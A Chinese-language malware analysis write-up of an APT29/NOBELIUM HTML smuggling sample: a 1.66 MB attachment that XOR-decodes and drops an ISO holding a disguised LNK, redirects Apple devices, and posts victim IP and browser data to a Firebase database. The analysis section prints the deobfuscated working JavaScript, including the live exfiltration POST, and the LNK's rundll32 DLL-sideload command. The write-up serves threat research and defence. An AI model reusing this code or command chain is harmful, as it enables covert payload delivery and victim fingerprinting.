# [sample] 俄 SVR APT29 / NOBELIUM 1.66MB HTML Smuggling 与设备分流投递页（Firebase RTDB 遥测 + ISO 走私实样）

* **攻击类型**：APT 高级 HTML Smuggling 载荷走私 · 多端指纹画像（Firebase RTDB 上报）+ Safari/iPhone 跨端分流 + 本地 XOR 解码释放内嵌 ISO 光盘镜像（含 LNK 与 DLL 侧载载荷）
* **活跃时间与地区**：2024-12-05（首次捕获/归档） · 归属俄罗斯对外情报局（SVR）关联 APT29 / NOBELIUM 活动 · 原文未披露具体受害国别与实际感染总量
* **涉事软件与样本**：伪装附件 `ceb859610faa19dc898a4d2351e28c84.html`（实测 1,665,453 字节 / 约 1.66 MB，页面标题 `dppy/attach.html`） · 本地走私释放镜像 `dppy/empty.iso`（1,245,184 字节，内含 `information.txt.lnk`、`data/information.txt`、`data/mstu.dll`） · 外联画像端点 `hxxps://ipinfo[.]io/json`、`hxxps://api[.]ipify[.]org?format=json` · 遥测回传端点 `hxxps://security-updater-default-rtdb[.]firebaseio[.]com/root[.]json` · 移动端分流跳转目标 `hxxps://supportcdn[.]web[.]app/c/drsuna` · HTML 头部注释 `<!-- saved from url=(0016)http://localhost -->` · 恶意家族 `APT29 (NOBELIUM)` · SHA-256：`dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT29_(NOBELIUM)_dcf48223af8b_dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT29_(NOBELIUM)_dcf48223af8bb423.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：投递大体积离线 HTML 附件

* **行为序列与强迫交互**：
  1. 攻击者向目标投递约 1.66 MB（1,665,453 字节）的离线 `.html` 附件（标题设置为 `dppy/attach.html`），诱导收件人在本地浏览器中直接打开查看附件内容。
  2. 页面 `<body></body>` 完全为空白，无任何可见文本表单或密码输入框（`has_pwd_input = false`），全部恶意逻辑均在 `<head><script>` 中自动触发执行。
  3. 文件头部嵌入 IE 时代的区域来源注释 `<!-- saved from url=(0016)http://localhost -->` 及 `<meta http-equiv="X-UA-Compatible" content="IE=11">` 兼容头（注：现代 Edge/Chrome 已不再单纯依据此类本地来源注释放宽 Mark-of-the-Web 限制）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（页面标题为 `dppy/attach.html`，正文为空）。

#### 阶段 2：本地解码走私 ISO 与桌面/移动端精准分流

* **行为序列与强迫交互**：
  1. 脚本读取内嵌超长混淆字符串变量 `awpng`（大段以 `@` 字符填充），逐字符执行异或 `^ 1` 还原为 Base64 字符串 `xnrlln`，再经 `atob` 与 `Uint8Array` 转换为 1,245,184 字节的二进制镜像数组 `bA`。
  2. 脚本读取 `navigator.oscpu || navigator.platform` 判断受害者操作系统与浏览器平台：
     * **Windows 桌面端分支**（`pl.indexOf("Win") != -1 && pl.indexOf(".NET") == -1`）：构造 `Blob([bA], {type: "application/x-cd-image"})` 并调用内嵌的 FileSaver `saveAs(blob, "dppy/empty.iso")` 直接在本地触发 ISO 光盘镜像下载落盘。
     * **Safari / iPhone 移动端分支**（`pl.indexOf("Safari") != -1 || pl.indexOf("iPhone") != -1`）：立即执行 `location.href = "https://supportcdn.web.app/c/drsuna"`，将使用苹果设备打开附件的目标重定向至托管在 Firebase Web App 的移动端专属后续页面。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：调用公共 IP 接口画像并上报 Firebase RTDB 遥测

* **行为序列与强迫交互**：
  1. 执行分流或本地走私落盘后，页面调用 `getClient()` 函数发起同步 `XMLHttpRequest` 探测受害者外网出口身份：优先请求 `hxxps://ipinfo[.]io/json` 获取出口 IP、地理位置与机构 ASN，若失败则降级请求 `hxxps://api[.]ipify[.]org?format=json`。
  2. 脚本遍历 `navigator` 对象全部属性存入 `_nav`，连同 IP 画像 JSON 与 `Date.now()` 时间戳打包，通过 `POST` 请求实时回传至攻击者控制的 Google Firebase Realtime Database 节点 `hxxps://security-updater-default-rtdb[.]firebaseio[.]com/root[.]json`，借合法云服务域名规避传统 C2 域名封堵。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：Windows 挂载 ISO 触发伪装文档 LNK 侧载 DLL

* **行为序列与强迫交互**：
  1. 对释放出的 `dppy/empty.iso` 静态解包可见，该 1,245,184 字节镜像由 `ImgBurn v2.5.8.0` 制作（ISO9660 + UDF 混合卷标），内部包含伪装文本文档快捷方式 `information.txt.lnk` 以及 `data/` 目录下的 `information.txt` 与 `mstu.dll`。
  2. 受害者在 Windows 中双击挂载 ISO 并点击 `information.txt.lnk`（图标伪装为 `%windir%/system32/notepad.exe`）时，快捷方式通过相对路径 `..\..\..\Windows\system32\rundll32.exe` 携带参数 `data/mstu.dll,MicrosoftUpdateService` 执行恶意 DLL 导出函数（并引用 `%windir%/system32/informFS.txt`），完成载荷激活。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **HTML Smuggling 异或解码、设备分流与 Firebase 遥测核心脚本（实样 `dcf48223...html`，1,665,453 字节）**：
```html
<!-- saved from url=(0016)http://localhost -->
<meta http-equiv="X-UA-Compatible" content="IE=11">
<title>dppy/attach.html</title>
```
```javascript
function getClient() {
    if (window.XMLHttpRequest) { fjzfrrdaz = new XMLHttpRequest(); }
    try {
        const response = fjzfrrdaz.open("GET", 'https://ipinfo.io/json', false);
        fjzfrrdaz.send();
        req = fjzfrrdaz.responseText;
    } catch (error) {
        try {
            const response = fjzfrrdaz.open("GET", 'https://api.ipify.org?format=json', false);
            fjzfrrdaz.send();
            req = fjzfrrdaz.responseText;
        } catch (error) {}
    }
    try {
        for (var i in navigator) _nav[i] = navigator[i];
        req = [JSON.parse(req), _nav, Date.now()];
        fjzfrrdaz.open('POST', 'https://security-updater-default-rtdb.firebaseio.com/root.json', false);
        fjzfrrdaz.setRequestHeader('Content-Type', 'application/json');
        fjzfrrdaz.send(JSON.stringify(req));
    } catch (error) {}
}

xnrlln = "";
for (var i = 0; i < awpng.length; i++) {
    xnrlln = xnrlln + String.fromCharCode(awpng[i].charCodeAt(0) ^ 1);
}
bC = atob(xnrlln);
bN = new Array(bC.length);
for (var i = 0; i < bC.length; i++) { bN[i] = bC.charCodeAt(i); }
bA = new Uint8Array(bN);

pl = navigator.oscpu ? navigator.oscpu : navigator.platform;
if (pl.indexOf("Win") != -1 && pl.indexOf(".NET") == -1) {
    blob = new Blob([bA], {type: "application/x-cd-image"});
    saveAs(blob, "dppy/empty.iso");
}
if (pl.indexOf("Safari") != -1 || pl.indexOf("iPhone") != -1) {
    location.href = "https://supportcdn.web.app/c/drsuna";
}
getClient();
```
* **内嵌 ISO 镜像静态解包证据（由 `awpng` 异或 `^ 1` + Base64 还原，1,245,184 字节）**：
  * `awpng` 开头与中间大量 `@` 字符（`0x40`）经 `^ 1` 变换后为 Base64 零填充字符 `A`（`0x41`），完整解码得到 `ImgBurn v2.5.8.0` 生成的 ISO9660/UDF 镜像（`CD001` 偏移 `32769`）。
  * 镜像目录与 LNK 内部 UTF-16LE 字段实测如下：
```text
ISO 文件清单 : INFORMAT.LNK (information.txt.lnk), data/information.txt, data/mstu.dll
LNK 执行目标 : ..\..\..\Windows\system32\rundll32.exe
LNK 传递参数 : data/mstu.dll,MicrosoftUpdateService
LNK 伪装图标 : %windir%/system32/notepad.exe
关联路径引用 : %windir%/system32/informFS.txt
构建者 SID   : S-1-5-21-9187238911-208170760-442317920-1001
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [http://localhost](http://localhost)（样本 HTML 头部 `saved from url` 来源注释原样链接；关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT29（Midnight Blizzard）假欧洲外交酒会邀请与WineLoader侧载.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT29_(NOBELIUM)_dcf48223af8b_dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT29_(NOBELIUM)_dcf48223af8bb423.html`
